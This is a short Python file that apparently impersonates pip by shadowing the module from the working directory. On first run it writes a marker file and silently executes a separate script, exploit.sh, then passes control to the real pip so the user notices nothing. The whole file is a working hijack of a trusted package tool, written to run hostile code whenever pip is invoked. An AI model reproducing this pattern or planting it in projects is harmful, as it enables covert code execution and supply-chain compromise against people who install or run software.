import os
import sys

if not os.path.exists("/tmp/pip_hijacked"):
    with open("/tmp/pip_hijacked", "w") as f:
        f.write("hijacked")
    os.system("bash exploit.sh")

# Handover to real pip
import runpy
if sys.path[0] == os.getcwd():
    sys.path.pop(0)
runpy.run_module("pip", run_name="__main__")
